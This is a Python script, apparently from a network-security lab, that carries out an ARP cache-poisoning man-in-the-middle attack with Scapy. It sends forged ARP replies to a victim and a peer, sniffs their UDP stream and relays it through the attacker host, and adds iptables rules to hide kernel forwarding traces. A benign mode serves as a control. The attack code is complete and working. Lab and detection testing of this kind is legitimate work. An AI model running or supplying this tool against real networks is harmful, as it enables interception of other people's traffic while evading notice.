#!/usr/bin/env python3
"""Userspace ARP cache-poisoning relay for the arp-mitm lab.

No kernel forwarding is involved: after poisoning both ARP caches, Scapy reads
frames addressed to the attacker's MAC and emits the same IP packet again with
the Ethernet destination of the real endpoint."""
import fcntl
import os
import socket
import struct
import subprocess
import sys
import threading
import time

PORT = int(os.environ.get("STREAM_PORT", "5000"))
VICTIM_IP = os.environ.get("VICTIM_IP", "203.0.113.10")
PEER_IP = os.environ.get("PEER_IP", "203.0.113.20")
VICTIM_MAC = os.environ.get("VICTIM_MAC", "02:00:00:00:00:10").lower()
PEER_MAC = os.environ.get("PEER_MAC", "02:00:00:00:00:20").lower()
ATTACKER_IP = os.environ.get("ATTACKER_IP", "203.0.113.30")
ATTACKER_MAC = os.environ.get("ATTACKER_MAC", "02:00:00:00:00:30").lower()
DIRECT_SECONDS = float(os.environ.get("DIRECT_SECONDS", "4"))
RELAY_SECONDS = float(os.environ.get("RELAY_SECONDS", "8"))
POISON_INTERVAL = float(os.environ.get("POISON_INTERVAL", "0.7"))
MIN_RELAYED = int(os.environ.get("MIN_RELAYED", "2"))
IFACE = os.environ.get("IFACE", "eth0")


def set_mac(mac, ifname=IFACE):
    octets = bytes(int(part, 16) for part in mac.split(":"))
    if len(octets) != 6:
        raise ValueError(f"bad MAC address {mac!r}")
    ifreq = struct.pack("16sH6B8s", ifname.encode(), socket.AF_UNIX, *octets, b"\x00" * 8)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        fcntl.ioctl(sock.fileno(), 0x8924, ifreq)   # SIOCSIFHWADDR
    finally:
        sock.close()


def relay_endpoint(ip_src, ip_dst, eth_src, eth_dst):
    """Return (destination MAC, direction) for a victim/peer IP frame sent to the attacker MAC."""
    eth_src, eth_dst = eth_src.lower(), eth_dst.lower()
    if eth_dst != ATTACKER_MAC:
        return None
    if ip_src == PEER_IP and ip_dst == VICTIM_IP and eth_src == PEER_MAC:
        return VICTIM_MAC, "peer-to-victim"
    if ip_src == VICTIM_IP and ip_dst == PEER_IP and eth_src == VICTIM_MAC:
        return PEER_MAC, "victim-to-peer"
    return None


def announce_presence(sendp, Ether, ARP):
    """Truthfully announce the attacker's own binding, as a quiet host can when it joins."""
    frame = (Ether(src=ATTACKER_MAC, dst="ff:ff:ff:ff:ff:ff") /
             ARP(op=2, hwsrc=ATTACKER_MAC, psrc=ATTACKER_IP,
                 hwdst="ff:ff:ff:ff:ff:ff", pdst=ATTACKER_IP))
    for _ in range(3):
        sendp(frame, iface=IFACE, verbose=False)
        time.sleep(0.3)


def probe_victim(sendp, Ether, IP, ICMP):
    """Send the same harmless ICMP probe in both modes, so the attacker host is visible by its IP."""
    frame = (Ether(src=ATTACKER_MAC, dst=VICTIM_MAC) /
             IP(src=ATTACKER_IP, dst=VICTIM_IP) / ICMP() / b"arp-mitm-presence")
    for _ in range(2):
        sendp(frame, iface=IFACE, verbose=False)
        time.sleep(0.2)


def run_benign():
    from scapy.all import ARP, Ether, ICMP, IP, sendp

    set_mac(ATTACKER_MAC)
    announce_presence(sendp, Ether, ARP)
    time.sleep(DIRECT_SECONDS)
    probe_victim(sendp, Ether, IP, ICMP)
    time.sleep(RELAY_SECONDS)
    print("benign: victim/peer stream left direct; no ARP poisoning", flush=True)
    return 0


def suppress_kernel_side_effects():
    """Keep kernel forwarding artifacts out of the userspace relay's trace."""
    commands = [
        ["iptables", "-A", "OUTPUT", "-p", "icmp", "--icmp-type", "redirect", "-j", "DROP"],
        ["iptables", "-A", "FORWARD", "-p", "udp", "-s", PEER_IP, "-d", VICTIM_IP, "-j", "DROP"],
        ["iptables", "-A", "FORWARD", "-p", "udp", "-s", VICTIM_IP, "-d", PEER_IP, "-j", "DROP"],
    ]
    for command in commands:
        subprocess.run(command, check=True)


def run_attack():
    from scapy.all import ARP, Ether, ICMP, IP, UDP, sendp, sniff

    set_mac(ATTACKER_MAC)
    suppress_kernel_side_effects()
    announce_presence(sendp, Ether, ARP)
    print(f"attack: direct exchange for {DIRECT_SECONDS:g}s before poisoning", flush=True)
    time.sleep(DIRECT_SECONDS)
    probe_victim(sendp, Ether, IP, ICMP)
    stop = threading.Event()

    def poison():
        replies = (
            Ether(src=ATTACKER_MAC, dst=VICTIM_MAC) /
            ARP(op=2, hwsrc=ATTACKER_MAC, psrc=PEER_IP, hwdst=VICTIM_MAC, pdst=VICTIM_IP),
            Ether(src=ATTACKER_MAC, dst=PEER_MAC) /
            ARP(op=2, hwsrc=ATTACKER_MAC, psrc=VICTIM_IP, hwdst=PEER_MAC, pdst=PEER_IP),
        )
        while not stop.is_set():
            for reply in replies:
                sendp(reply, iface=IFACE, verbose=False)
            stop.wait(POISON_INTERVAL)

    poisoner = threading.Thread(target=poison, daemon=True)
    poisoner.start()
    counts = {"peer-to-victim": 0, "victim-to-peer": 0}
    deadline = time.monotonic() + RELAY_SECONDS

    def forward(pkt):
        if not pkt.haslayer(Ether) or not pkt.haslayer(IP) or not pkt.haslayer(UDP):
            return
        udp = pkt[UDP]
        if int(udp.sport) != PORT and int(udp.dport) != PORT:
            return
        eth, ip = pkt[Ether], pkt[IP]
        relay = relay_endpoint(ip.src, ip.dst, eth.src, eth.dst)
        if relay is None:
            return
        dst_mac, direction = relay
        relay_ip = ip.copy()
        relay_ip.len = None
        relay_ip.chksum = None
        relay_ip[UDP].len = None
        relay_ip[UDP].chksum = None
        sendp(Ether(src=ATTACKER_MAC, dst=dst_mac) / relay_ip, iface=IFACE, verbose=False)
        counts[direction] += 1

    while time.monotonic() < deadline:
        sniff(iface=IFACE, store=False, timeout=1, prn=forward)
    stop.set()
    poisoner.join(timeout=2)
    print("attack: relayed " + ", ".join(f"{n} {direction}" for direction, n in sorted(counts.items())), flush=True)
    missing = [direction for direction, n in counts.items() if n < MIN_RELAYED]
    if missing:
        print("attack failed: too few relayed frame(s) " + ", ".join(missing), file=sys.stderr, flush=True)
        return 1
    return 0


if __name__ == "__main__":
    if len(sys.argv) != 2 or sys.argv[1] not in ("attack", "benign"):
        print("usage: arp_mitm.py attack|benign", file=sys.stderr)
        sys.exit(2)
    sys.exit(run_attack() if sys.argv[1] == "attack" else run_benign())
